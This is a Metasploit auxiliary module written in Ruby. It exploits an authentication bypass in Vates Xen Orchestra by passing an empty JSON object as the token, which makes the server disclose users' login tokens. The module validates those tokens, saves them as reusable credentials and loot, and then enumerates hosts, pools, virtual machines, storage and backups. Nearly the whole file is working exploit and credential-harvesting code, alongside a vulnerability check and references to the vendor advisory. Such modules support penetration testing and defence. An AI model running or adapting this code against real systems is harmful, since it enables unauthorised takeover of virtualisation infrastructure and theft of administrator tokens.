# frozen_string_literal: true

##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HTTP::XenOrchestra
  include Msf::Auxiliary::Report
  prepend Msf::Exploit::Remote::AutoCheck

  INVENTORY_ACTIONS = {
    'LIST_HOSTS' => %w[hosts].freeze,
    'LIST_POOLS' => %w[pools].freeze,
    'LIST_VMS' => %w[vms].freeze,
    'LIST_STORAGE' => %w[srs].freeze,
    'LIST_BACKUPS' => %w[backup-repositories backup-jobs backup-archives].freeze
  }.freeze

  INVENTORY_COLUMNS = {
    'hosts' => { 'ID' => ['id'], 'Name' => ['name_label'], 'Address' => ['address'], 'Pool' => ['$pool'] }.freeze,
    'pools' => { 'ID' => ['id'], 'Name' => ['name_label'], 'Master' => ['master'], 'Default SR' => ['default_SR'] }.freeze,
    'vms' => { 'ID' => ['id'], 'Name' => ['name_label'], 'Power state' => ['power_state'], 'Pool' => ['$pool'] }.freeze,
    'srs' => { 'ID' => ['id'], 'Name' => ['name_label'], 'Type' => ['SR_type'], 'Size' => ['size'], 'Physical usage' => ['physical_usage'] }.freeze,
    'backup-repositories' => { 'ID' => ['id'], 'Name' => ['name'], 'Enabled' => ['enabled'], 'URL' => ['url'] }.freeze,
    'backup-jobs' => { 'ID' => ['id'], 'Name' => ['name'], 'Type' => ['type'], 'Mode' => ['mode'] }.freeze,
    'backup-archives' => { 'ID' => ['id'], 'VM' => %w[vm name_label], 'Repository' => ['backupRepository'], 'Mode' => ['mode'], 'Timestamp' => ['timestamp'] }.freeze
  }.freeze

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Vates Xen Orchestra Authentication Bypass and Token Disclosure',
        'Description' => %q{
          Xen Orchestra accepts a JSON object where an authentication token ID
          is expected. An empty object causes an unfiltered token lookup, which
          authenticates the request as the first token's owner if that token is
          unexpired and its user still exists. This module retrieves that user's
          login tokens, validates each token, and saves reusable credentials.
          Inventory actions use a recovered or supplied token to list hosts,
          pools, virtual machines, storage repositories, and backups.

          The issue was introduced in June 2022. Xen Orchestra 6.9.2 and 6.10.1
          include the fix, as do xo-server 5.211.2 and 5.213.1. A negative check
          cannot distinguish a patched installation from one without a usable
          first token.
        },
        'Author' => [
          'Filip Magic (@mad31k)', # Vulnerability discovery
          'Christoffer Olsen', # Vulnerability discovery
          'ALPHA-BET', # Public proof of concept
          'bwatters-r7' # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-133469'],
          ['GHSA', '2r3w-c2vx-fv5g'],
          ['URL', 'https://docs.vates.tech/security-advisories/advisories/2026/vates-sa-2026-062/'],
          ['URL', 'https://github.com/vatesfr/xen-orchestra/pull/10748'],
          ['URL', 'https://github.com/alpha-bet-404/CVE-2026-133469-Exploit']
        ],
        'DisclosureDate' => '2026-11-10',
        'DefaultOptions' => { 'RPORT' => 443, 'SSL' => true },
        'Actions' => [
          ['RECOVER_TOKENS', { 'Description' => 'Recover and validate login tokens' }],
          ['LIST_HOSTS', { 'Description' => 'List managed hosts' }],
          ['LIST_POOLS', { 'Description' => 'List managed pools' }],
          ['LIST_VMS', { 'Description' => 'List virtual machines' }],
          ['LIST_STORAGE', { 'Description' => 'List storage repositories' }],
          ['LIST_BACKUPS', { 'Description' => 'List backup repositories, jobs, and archives' }]
        ],
        'DefaultAction' => 'RECOVER_TOKENS',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'SideEffects' => [IOC_IN_LOGS],
          'Reliability' => [EVENT_DEPENDENT]
        }
      )
    )

    register_options([
      OptString.new('TARGETURI', [true, 'Base path to Xen Orchestra', '/']),
      OptString.new('TOKEN', [false, 'Existing login token; leave blank to recover one'], conditions: ['ACTION', '!=', 'RECOVER_TOKENS'])
    ])
  end

  def check
    authentication = authentication_context
    @authentication = authentication[:tokens] || authentication[:user] ? { target: target_identity, result: authentication } : nil
    authentication[:check]
  end

  def run
    authentication = @authentication && @authentication[:target] == target_identity ? @authentication[:result] : authentication_context
    @authentication = nil

    if supplied_token
      fail_with(Failure::NoAccess, authentication[:check].reason) unless authentication[:user]
      credential = save_token(supplied_token, authentication[:user])
      print_good("Authenticated as #{credential['username']} with permission #{credential['permission']}")
    else
      fail_with(Failure::NotVulnerable, authentication[:check].reason) unless authentication[:tokens]
      report_vuln(host: rhost, port: rport, proto: 'tcp', name: name, refs: references, info: authentication[:check].reason)
      credential = recover_tokens(authentication[:tokens]).first
    end

    report_service(host: rhost, port: rport, proto: 'tcp', name: ssl ? 'https' : 'http', info: 'Xen Orchestra REST API')
    return if action.name == 'RECOVER_TOKENS'

    print_status("Listing inventory as #{credential['username']} (#{credential['permission']})")
    INVENTORY_ACTIONS.fetch(action.name).each { |resource| list_collection(resource, credential['id']) }
  rescue Rex::ConnectionError, Rex::ConnectionTimeout, Timeout::Error => e
    elog('Xen Orchestra action failed', error: e)
    fail_with(Failure::Unreachable, "Xen Orchestra action failed: #{e.message}")
  end

  private

  def supplied_token
    datastore['TOKEN'].presence unless action.name == 'RECOVER_TOKENS'
  end

  def target_identity
    [rhost, rport, ssl, vhost, target_uri.path, supplied_token]
  end

  def authentication_context
    return discover_tokens unless supplied_token

    result = xen_orchestra_user(token: supplied_token)
    unless result[:user]
      status = result[:response] ? "HTTP #{result[:response].code}" : 'no response'
      return { check: Exploit::CheckCode::Unknown("TOKEN did not authenticate a Xen Orchestra user (#{status}); unset TOKEN to test the vulnerability") }
    end

    result.merge(check: Exploit::CheckCode::Detected('The supplied token authenticated successfully; CVE-2026-133469 was not tested'))
  rescue Rex::ConnectionError, Rex::ConnectionTimeout, Timeout::Error => e
    elog('Xen Orchestra token authentication failed', error: e)
    { check: Exploit::CheckCode::Unknown("Token authentication failed: #{e.message}") }
  end

  def save_token(token, user)
    username = user['username'].presence || user['email'].presence || user['name'].presence || user['id']
    proof = "GET #{normalize_uri(target_uri.path, *REST_PATH, 'users', 'me')} returned user #{user['id']} with permission #{user['permission']}"
    store_valid_credential(user: username, private: token, proof: proof)
    { 'id' => token, 'user_id' => user['id'], 'username' => username, 'permission' => user['permission'] }
  end

  def recover_tokens(tokens)
    validated = []
    tokens.each do |token|
      result = xen_orchestra_user(token: token['id'])
      response = result[:response]
      unless response
        vprint_error('Token validation failed because the server did not respond')
        next
      end

      user = result[:user]
      unless user && user['id'] == token['user_id']
        vprint_status("Skipping a token that did not authenticate its owner (HTTP #{response.code})")
        next
      end

      credential = save_token(token['id'], user)
      validated << token.merge(credential)
      print_good("Validated #{user['permission']} token for #{credential['username']}: #{token['id']}")
    end

    fail_with(Failure::NoAccess, 'Disclosed tokens could not be used to authenticate') if validated.empty?

    loot = store_loot('xen_orchestra.authentication_tokens', 'application/json', rhost, JSON.pretty_generate(validated), 'xen_orchestra_tokens.json', 'Validated Xen Orchestra authentication tokens')
    print_good("Saved #{validated.length} validated token(s) to #{loot}")
    validated
  end

  def list_collection(resource, token)
    vprint_status("Requesting the #{resource} collection")
    result = xen_orchestra_collection(resource, token: token)
    response = result[:response]
    fail_with(Failure::Unreachable, "The #{resource} collection did not respond") unless response
    fail_with(Failure::NoAccess, "The token cannot read #{resource} (HTTP #{response.code})") if [401, 403].include?(response.code)
    fail_with(Failure::NotFound, "The #{resource} REST endpoint is unavailable on this Xen Orchestra version") if response.code == 404

    objects = result[:objects]
    fail_with(Failure::UnexpectedReply, "The #{resource} collection returned an unexpected response (HTTP #{response.code})") unless objects

    unless objects.empty?
      columns = INVENTORY_COLUMNS.fetch(resource)
      table = Rex::Text::Table.new('Header' => "Xen Orchestra #{resource}", 'Columns' => columns.keys)
      objects.each { |entry| table << columns.values.map { |path| entry.dig(*path).to_s } }
      print_line(table.to_s)
    end

    loot = store_loot("xen_orchestra.#{resource}", 'application/json', rhost, JSON.pretty_generate(objects), "xen_orchestra_#{resource}.json", "Xen Orchestra #{resource}")
    print_good("Saved #{objects.length} #{resource} object(s) to #{loot}")
  end

  def discover_tokens
    rejected = xen_orchestra_request('users', 'me', 'authentication_tokens', token: Rex::Text.rand_text_alphanumeric(43))
    return { check: Exploit::CheckCode::Unknown('The authentication-token endpoint did not respond') } unless rejected
    unless [401, 403].include?(rejected.code)
      return { check: Exploit::CheckCode::Unknown("An invalid string token returned HTTP #{rejected.code}; authentication enforcement could not be established") }
    end

    # cookie-parser decodes j:%7B%7D to {}, which reaches Collection#first.
    response = xen_orchestra_request('users', 'me', 'authentication_tokens', token: {})
    return { check: Exploit::CheckCode::Unknown('The empty-object token request did not respond') } unless response
    if [401, 403].include?(response.code)
      return { check: Exploit::CheckCode::Safe('The empty-object token was rejected; the server may be patched or have no usable first token') }
    end
    unless response.code == 200
      return { check: Exploit::CheckCode::Unknown("The empty-object token request returned HTTP #{response.code}") }
    end

    document = response.get_json_document
    unless document.is_a?(Array)
      return { check: Exploit::CheckCode::Unknown('The token endpoint did not return a Xen Orchestra token array') }
    end

    tokens = document.select do |entry|
      entry.is_a?(Hash) && entry['id'].is_a?(String) && !entry['id'].empty? &&
        entry['user_id'].is_a?(String) && !entry['user_id'].empty? && entry['expiration'].is_a?(Numeric)
    end
    if tokens.empty?
      return { check: Exploit::CheckCode::Unknown('The token endpoint returned no recognizable login tokens') }
    end

    { check: Exploit::CheckCode::Vulnerable("The empty-object token disclosed #{tokens.length} login token(s) after an invalid string token was rejected"), tokens: tokens }
  rescue Rex::ConnectionError, Rex::ConnectionTimeout, Timeout::Error => e
    elog('Xen Orchestra authentication probe failed', error: e)
    { check: Exploit::CheckCode::Unknown("The authentication probe failed: #{e.message}") }
  end
end
